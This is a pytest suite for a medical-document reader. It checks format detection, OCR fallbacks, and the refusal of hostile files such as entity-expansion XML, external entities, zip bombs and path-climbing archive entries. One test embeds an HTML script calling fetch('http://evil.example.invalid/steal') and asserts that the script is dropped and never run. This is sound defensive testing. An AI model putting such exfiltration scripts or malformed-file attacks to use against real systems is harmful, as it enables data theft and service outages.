"""balm.core.docread — every kind of document is opened from its bytes, and
every hostile one is turned away without harm. Synthetic files only, built in
memory by tests/lanes/records/records_synth.py."""
from __future__ import annotations

import io
import sys
import time
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))
import records_synth as S  # noqa: E402

from balm.core import docread as D  # noqa: E402

HAS_TESSERACT = D.tesseract_path() is not None
needs_tesseract = pytest.mark.skipif(not HAS_TESSERACT, reason="tesseract is not installed on this machine")


def words(text: str) -> str:
    return " ".join(text.split())


# ------------------------------------------------------------------ formats
FORMATS = [
    ("pdf", "pdf", lambda: S.text_pdf(S.CLINIC_NOTE), "Date of Service: 03/04/2026"),
    ("text", "text", lambda: S.CLINIC_NOTE.encode(), "Lisinopril 10 mg tablet, once daily"),
    ("markdown", "text", lambda: b"# Visit notes\n\n## Medications\n- **Lisinopril** 10 mg\n\n## Plan\nReturn soon.\n",
     "**Lisinopril** 10 mg"),
    ("csv", "sheet", lambda: b"Test,Result,Units,Range\nGlucose,112,mg/dL,70-99\nSodium,140,mmol/L,135-145\n",
     "Glucose 112 mg/dL 70-99"),
    ("tsv", "sheet", lambda: b"Test\tResult\tUnits\nGlucose\t112\tmg/dL\nSodium\t140\tmmol/L\n", "Sodium 140 mmol/L"),
    ("rtf", "office", lambda: S.rtf(S.LETTER), "Thank you for seeing this patient"),
    ("html", "web", lambda: S.html(S.CLINIC_NOTE), "Chief Complaint: Cough for three weeks."),
    ("docx", "office", lambda: S.docx(S.DISCHARGE_SUMMARY), "Discharge Date: 03/14/2026"),
    ("odt", "office", lambda: S.odt(S.LETTER), "Dear Dr. Sample,"),
    ("xlsx", "sheet", lambda: S.xlsx([["Test", "Result"], ["Glucose", 112]]), "Glucose 112"),
    ("ods", "sheet", lambda: S.ods([["Test", "Result"], ["Glucose", "112"]]), "Glucose 112"),
    ("eml", "email", lambda: S.eml("Your visit summary is below.\nPlan: return in two weeks.\n"),
     "Plan: return in two weeks."),
    ("ccda", "health", S.ccda, "Lisinopril 10 mg tablet, once daily"),
    ("fhir", "fhir", S.fhir_bundle, "Condition: Asthma (synthetic)"),
    ("zip", "archive", lambda: S.archive({"visit.txt": S.CLINIC_NOTE.encode(), "labs.pdf": S.text_pdf(S.LAB_REPORT)}),
     "Hemoglobin A1c 6.1 %"),
]


@pytest.mark.parametrize("kind,family,make,expect", FORMATS, ids=[f[0] for f in FORMATS])
def test_each_format_is_recognised_from_its_bytes_and_read(kind, family, make, expect):
    data = make()
    sniffed = D.sniff(data)
    assert (sniffed.kind, sniffed.family) == (kind, family)
    opened = D.open_document(data)
    assert opened.readable and opened.kind == kind and opened.why_not == ""
    assert expect in words(opened.text)
    assert opened.methods == ["text"], "these files carry their own text: nothing was recognised or guessed"
    assert opened.pages and opened.pages[0].start == 0 and opened.pages[-1].end == len(opened.text)


def test_the_file_name_is_never_asked():
    """sniff() and open_document() take bytes only: there is no name to trust."""
    import inspect

    assert list(inspect.signature(D.sniff).parameters) == ["data"]
    assert "name" not in inspect.signature(D.open_document).parameters
    # the same Word file is a Word file whatever it would have been called
    assert D.sniff(S.docx("Synthetic line")).kind == "docx"
    # a PDF header behind a few stray bytes is still a PDF; text that only mentions one is not
    assert D.sniff(b"\n\n" + S.text_pdf("Synthetic")).kind == "pdf"
    assert D.sniff(b"These notes explain what a %PDF- header is.\n" * 3).kind == "text"


def test_word_file_keeps_tables_headers_and_ignores_tab_stops():
    data = S.docx("Results below", table=[["Test", "Result"], ["Glucose", "112 mg/dL"]],
                  header="Lakeside General Hospital (synthetic)")
    opened = D.open_document(data)
    lines = opened.text.split("\n")
    assert lines[0] == "Lakeside General Hospital (synthetic)"
    assert "Results below" in lines, "a tab stop in the paragraph settings is not a tab in the text"
    assert "Glucose\t112 mg/dL" in opened.text
    assert opened.tables == [[["Test", "Result"], ["Glucose", "112 mg/dL"]]]


def test_spreadsheet_dates_and_columns():
    data = S.xlsx([["Test", "Date", "Result"], ["Glucose", "", 112], ["A1c", "", 6.1]],
                  date_cells={"B2": 46083, "B3": 46083})
    opened = D.open_document(data)
    assert opened.text.split("\n") == ["Sheet: Labs", "Test\tDate\tResult", "Glucose\t2026-03-02\t112",
                                       "A1c\t2026-03-02\t6.1"]


def test_rtf_drops_tables_of_fonts_and_pictures_and_decodes_characters():
    text = D.open_document(S.rtf("Line one\nLine two")).text
    assert text.startswith("Line one\nLine two")
    assert "Café € 5" in text
    assert "Helvetica" not in text and "89504e47" not in text and "Synthetic;" not in text


def test_email_reads_its_attachments_too():
    data = S.eml("Hello,\nYour documents are attached.\n", attachments=[
        ("summary.pdf", S.text_pdf(S.CLINIC_NOTE), "application/pdf"),
        ("old.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 600, "application/msword")])
    opened = D.open_document(data)
    text = words(opened.text)
    assert "Subject: Your visit summary (synthetic)" in text and "Your documents are attached." in text
    assert "Attachment: summary.pdf" in text and "Date of Service: 03/04/2026" in text
    assert "Attachment: old.doc (not read: This is an older Word, Excel or PowerPoint file" in text
    assert opened.notes == ["1 attachment inside this message was read too."]


def test_ccda_gives_sections_in_plain_text_and_keeps_its_tree():
    opened = D.open_document(S.ccda())
    lines = opened.text.split("\n")
    assert lines[:3] == ["Continuity of Care Document (synthetic)", "Document date: 2026-03-14",
                         "From: Lakeside General Hospital (synthetic)"]
    assert "Allergies" in lines and "Penicillin\tHives" in lines
    assert opened.tree is not None and opened.tree.tag == "ClinicalDocument"
    assert "tree" not in opened.as_dict() and "text" not in opened.as_dict()


# ------------------------------------------------------------------ pictures
@needs_tesseract
@pytest.mark.parametrize("fmt,kind", [("PNG", "png"), ("JPEG", "jpeg"), ("TIFF", "tiff"), ("GIF", "gif"),
                                      ("BMP", "bmp"), ("WEBP", "webp")])
def test_pictures_are_read_with_tesseract(fmt, kind):
    opened = D.open_document(S.image_bytes(S.MED_LIST, fmt))
    assert opened.kind == kind and opened.readable
    assert "Atorvastatin 20 mg tablet" in words(opened.text)
    assert opened.methods == ["ocr"]


@needs_tesseract
def test_a_scanned_pdf_is_read_with_tesseract_page_by_page():
    opened = D.open_document(S.scanned_pdf(S.DISCHARGE_SUMMARY))
    assert opened.readable and [p.method for p in opened.pages] == ["ocr"]
    assert "Discharge Date: 03/14/2026" in words(opened.text)


def fake_tesseract(monkeypatch, text="", conf=0.0, present=True):
    calls = []
    monkeypatch.setattr(D, "tesseract_path", lambda: "/synthetic/tesseract" if present else None)

    def run(png):
        calls.append(len(png))
        return text, conf
    monkeypatch.setattr(D, "run_tesseract", run)
    return calls


def test_good_tesseract_text_is_used_and_the_model_is_not_asked(monkeypatch):
    calls = fake_tesseract(monkeypatch, "Synthetic recognised line of text", 91.0)
    asked = []
    opened = D.open_document(S.image_bytes("x"), ocr=D.Ocr(vision=lambda png: asked.append(1) or "never used"))
    assert opened.text == "Synthetic recognised line of text" and opened.methods == ["ocr"]
    assert len(calls) == 1 and asked == []


def test_without_tesseract_the_vision_function_reads_the_picture(monkeypatch):
    fake_tesseract(monkeypatch, present=False)
    seen = []
    opened = D.open_document(S.image_bytes("x"), ocr=D.Ocr(vision=lambda png: seen.append(png[:8]) or "Words the model saw"))
    assert opened.text == "Words the model saw" and opened.methods == ["vision"]
    assert seen == [b"\x89PNG\r\n\x1a\n"], "the model is handed a PNG, one picture per call"


def test_poor_tesseract_text_goes_to_the_vision_function_when_there_is_one(monkeypatch):
    fake_tesseract(monkeypatch, "l1 I| ~~ rn", 21.0)
    opened = D.open_document(S.image_bytes("x"), ocr=D.Ocr(vision=lambda png: "A clear line from the model"))
    assert opened.text == "A clear line from the model" and opened.methods == ["vision"]
    # with no model allowed, the poor reading is kept and said to be poor
    opened = D.open_document(S.image_bytes("x"))
    assert opened.text == "l1 I| ~~ rn" and opened.methods == ["ocr"]
    assert any("hard to make out" in n for n in opened.notes)


def test_with_a_model_on_hand_only_a_confident_tesseract_reading_stands(monkeypatch):
    fake_tesseract(monkeypatch, "A fairly legible recognised line", 65.0)   # between OCR_USABLE and OCR_SURE
    with_model = D.open_document(S.image_bytes("x"), ocr=D.Ocr(vision=lambda png: "The line as the model read it"))
    assert with_model.methods == ["vision"] and with_model.text == "The line as the model read it"
    alone = D.open_document(S.image_bytes("x"))
    assert alone.methods == ["ocr"] and alone.text == "A fairly legible recognised line" and alone.notes == []
    # a model that returns nothing leaves the tesseract reading in place
    kept = D.open_document(S.image_bytes("x"), ocr=D.Ocr(vision=lambda png: ""))
    assert kept.methods == ["ocr"] and kept.text == "A fairly legible recognised line"
    # tesseract switched off by the caller: the model reads every picture page
    calls = fake_tesseract(monkeypatch, "never used", 99.0)
    only = D.open_document(S.image_bytes("x"), ocr=D.Ocr(tesseract=False, vision=lambda png: "Model only"))
    assert only.text == "Model only" and calls == []


def test_a_picture_nobody_can_read_says_so_in_plain_words(monkeypatch):
    fake_tesseract(monkeypatch, present=False)
    opened = D.open_document(S.image_bytes("x"))
    assert opened.readable and opened.text == "" and opened.methods == []
    assert opened.notes == ["1 page is a picture and could not be read here: text recognition is not installed "
                            "on this server, and the AI vision model was not allowed to look."]


def test_a_failing_vision_function_never_breaks_the_read(monkeypatch):
    fake_tesseract(monkeypatch, present=False)

    def boom(_png):
        raise RuntimeError("synthetic model outage")
    opened = D.open_document(S.image_bytes("x"), ocr=D.Ocr(vision=boom))
    assert opened.readable and opened.text == ""


def test_picture_pages_are_capped_per_document(monkeypatch):
    calls = fake_tesseract(monkeypatch, "Synthetic recognised line of text", 90.0)
    from PIL import Image

    frames = [Image.new("L", (40, 40), 255) for _ in range(6)]
    buf = io.BytesIO()
    frames[0].save(buf, "TIFF", save_all=True, append_images=frames[1:])
    opened = D.open_document(buf.getvalue(), ocr=D.Ocr(max_ocr_pages=2))
    assert len(calls) == 2 and [p.method for p in opened.pages] == ["ocr", "ocr", "none", "none", "none", "none"]
    assert any("4 pages that are pictures were not read" in n for n in opened.notes)


def test_tesseract_is_run_without_a_shell_on_standard_input(monkeypatch):
    seen = {}

    def run(cmd, **kw):
        seen.update(cmd=cmd, kw=kw)
        header = "level\tpage_num\tblock_num\tpar_num\tline_num\tword_num\tleft\ttop\twidth\theight\tconf\ttext\n"
        rows = ["5\t1\t1\t1\t1\t1\t0\t0\t9\t9\t96.0\tSynthetic", "5\t1\t1\t1\t1\t2\t0\t0\t9\t9\t94.0\tline",
                "5\t1\t1\t1\t2\t1\t0\t0\t9\t9\t90.0\tsecond", "5\t1\t2\t1\t1\t1\t0\t0\t9\t9\t92.0\tblock"]
        return type("P", (), {"returncode": 0, "stdout": (header + "\n".join(rows)).encode(), "stderr": b""})()
    monkeypatch.setattr(D, "tesseract_path", lambda: "/synthetic/tesseract")
    monkeypatch.setattr(D.subprocess, "run", run)
    text, conf = D.run_tesseract(b"PNGDATA")
    assert text == "Synthetic line\nsecond\n\nblock" and 90 < conf < 96
    assert seen["cmd"] == ["/synthetic/tesseract", "stdin", "stdout", "--psm", "3", "-l", "eng", "tsv"]
    assert seen["kw"]["input"] == b"PNGDATA" and "shell" not in seen["kw"] and seen["kw"]["timeout"] > 0


# ------------------------------------------------------------------ stored, not read
@pytest.mark.parametrize("data,reason,says,hint", [
    (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 600, "ole", "older Word, Excel or PowerPoint", "save it as PDF"),
    (b"\0\0\0\x18ftypheic\0\0\0\0mif1heic" + b"\0" * 64, "heic", "iPhone-format photo (HEIC)", "as PDF"),
    (b"\0" * 128 + b"DICM" + b"\0" * 64, "dicom", "medical image file (DICOM)", "Imaging card"),
    (b"\x1f\x8b\x08\0" + b"\0" * 64, "packed", "compressed archive BALM cannot open", ".zip"),
    (bytes(range(256)) * 8, "unknown", "does not recognise this kind of file", "export it as PDF"),
])
def test_formats_that_cannot_be_opened_come_back_with_a_plain_reason(data, reason, says, hint):
    opened = D.open_document(data)
    assert not opened.readable and opened.reason == reason and opened.text == ""
    assert says in opened.why_not and hint in opened.suggestion
    assert not D.sniff(data).opens


def test_a_locked_pdf_is_explained_not_refused_with_an_error():
    opened = D.open_document(S.locked_pdf())
    assert not opened.readable and opened.reason == "pdf_locked"
    assert opened.why_not == "This PDF is locked with a password, so BALM cannot read it."
    assert "new PDF without one" in opened.suggestion


def test_damaged_files_never_raise():
    for data in (b"%PDF-1.4\n% nothing here\n%%EOF\n", b"\x89PNG\r\n\x1a\n" + b"not a picture",
                 b"PK\x03\x04" + b"\0" * 40, b"{\\rtf1" + b"{" * 5000, b"<?xml version='1.0'?><a><b></a>"):
        opened = D.open_document(data)
        assert isinstance(opened, D.Opened)
        assert opened.readable or (opened.why_not and "Traceback" not in opened.why_not)


# ------------------------------------------------------------------ hostile documents
def test_entity_expansion_is_refused_before_anything_expands():
    t0 = time.monotonic()
    opened = D.open_document(S.billion_laughs())
    assert time.monotonic() - t0 < 1.0
    assert not opened.readable and opened.reason == "hostile" and opened.text == ""
    with pytest.raises(D.Hostile):
        list(D.xml_events(S.billion_laughs()))


def test_external_entities_are_never_resolved():
    opened = D.open_document(S.external_entity())
    assert not opened.readable and opened.reason == "hostile"
    assert "root:" not in opened.text
    with pytest.raises(D.Hostile):
        D.xml_tree(S.external_entity())


def test_an_office_file_with_entity_declarations_is_not_opened():
    opened = D.open_document(S.docx_with_entities())
    assert not opened.readable and opened.reason == "hostile" and "expanded" not in opened.text


def test_a_zip_bomb_is_refused_from_what_it_states():
    bomb = S.zip_bomb(64)
    assert len(bomb) < 200_000
    opened = D.open_document(bomb)
    assert not opened.readable and opened.reason == "hostile"
    with pytest.raises(D.Hostile):
        D.zip_members(bomb)


def test_an_entry_that_holds_more_than_it_states_is_never_read_past_its_size():
    opened = D.open_document(S.lying_zip())
    assert not opened.readable and opened.reason in ("hostile", "damaged")
    with pytest.raises((D.Hostile, D.Malformed)):
        D.zip_members(S.lying_zip())


def test_archive_entry_names_cannot_climb_and_a_zip_inside_is_not_opened():
    inner = S.archive({"deep.txt": b"Synthetic text that must not be read"})
    data = S.archive({"../../etc/notes.txt": b"Synthetic note", "folder/visit.txt": S.CLINIC_NOTE.encode(),
                      "__MACOSX/._visit.txt": b"junk", ".DS_Store": b"junk", "inner.zip": inner})
    members, notes = D.zip_members(data)
    assert [name for name, _data in members] == ["etc / notes.txt", "folder / visit.txt", "inner.zip"]
    opened = D.open_document(data)
    assert "File: inner.zip (not read: This is a file packed inside another packed file" in words(opened.text)
    assert "Synthetic text that must not be read" not in opened.text


def test_absurd_nesting_is_refused():
    t0 = time.monotonic()
    opened = D.open_document(S.deep_xml(5000))
    assert time.monotonic() - t0 < 2.0
    assert not opened.readable and opened.reason == "hostile"


def test_a_pdf_that_claims_5000_pages_is_read_only_as_far_as_it_goes():
    t0 = time.monotonic()
    opened = D.open_document(S.pdf(["The only page there is"], claimed_pages=5000))
    assert time.monotonic() - t0 < 5.0
    assert opened.readable and opened.text == "The only page there is" and len(opened.pages) == 1
    assert opened.page_count == 5000
    assert opened.notes[0] == "This PDF says it has 5,000 pages; BALM read the first 1."


def test_a_long_real_pdf_stops_at_the_page_cap(monkeypatch):
    monkeypatch.setattr(D, "MAX_PDF_PAGES", 3)
    opened = D.open_document(S.pdf([[f"Synthetic page {n} of the record"] for n in range(1, 6)]))
    assert len(opened.pages) == 3 and "Synthetic page 3" in opened.text and "Synthetic page 4" not in opened.text
    assert opened.notes == ["This PDF says it has 5 pages; BALM read the first 3."]


def test_scripts_and_remote_addresses_in_html_are_dropped_never_run_or_fetched(monkeypatch):
    import socket
    import urllib.request

    def no_network(*_a, **_k):
        raise AssertionError("a document must never make BALM open a connection")
    monkeypatch.setattr(socket, "create_connection", no_network)
    monkeypatch.setattr(socket.socket, "connect", no_network)
    monkeypatch.setattr(urllib.request, "urlopen", no_network)
    data = S.html(S.CLINIC_NOTE, script="document.title='RAN'; fetch('http://evil.example.invalid/steal')")
    opened = D.open_document(data)
    assert opened.readable and "Chief Complaint: Cough for three weeks." in words(opened.text)
    for gone in ("RAN", "evil.example.invalid", "tracker.example.invalid", "color:red", "fetch("):
        assert gone not in opened.text
    assert opened.notes == ["This web page carried scripts or embedded objects. BALM ignored them; "
                            "nothing in the page was run or fetched."]


def test_a_picture_that_states_enormous_dimensions_is_not_decoded():
    opened = D.open_document(S.huge_png())
    assert not opened.readable and opened.reason == "image_huge"
    assert D.render_preview(S.huge_png()) is None


def test_repeat_counts_in_a_spreadsheet_do_not_multiply_the_output():
    t0 = time.monotonic()
    opened = D.open_document(S.ods([["Test", "Result"], ["Glucose", "112"]], repeat=1_000_000))
    assert time.monotonic() - t0 < 2.0
    assert opened.text == "Sheet: Results\nTest\tResult\nGlucose\t112"


def test_very_long_text_is_cut_and_said_to_be_cut(monkeypatch):
    monkeypatch.setattr(D, "MAX_TEXT_CHARS", 500)
    opened = D.open_document(("Synthetic line of a long record.\n" * 200).encode())
    assert len(opened.text) <= 500 and opened.truncated
    assert opened.notes == ["This document is very long; BALM kept the first 500 characters of its text."]


# ------------------------------------------------------------------ previews
def test_preview_of_a_pdf_page_and_a_picture_is_a_png_and_nothing_else_has_one():
    from PIL import Image

    png = D.render_preview(S.pdf([["Page one"], ["Page two"]]), 2)
    assert png[:8] == b"\x89PNG\r\n\x1a\n"
    assert max(Image.open(io.BytesIO(png)).size) <= D.PREVIEW_LONG_SIDE
    assert D.render_preview(S.pdf(["Only page"]), 2) is None
    assert D.render_preview(S.image_bytes("Synthetic", "JPEG"))[:8] == b"\x89PNG\r\n\x1a\n"
    assert D.render_preview(S.docx("Synthetic")) is None
    assert D.render_preview(b"") is None
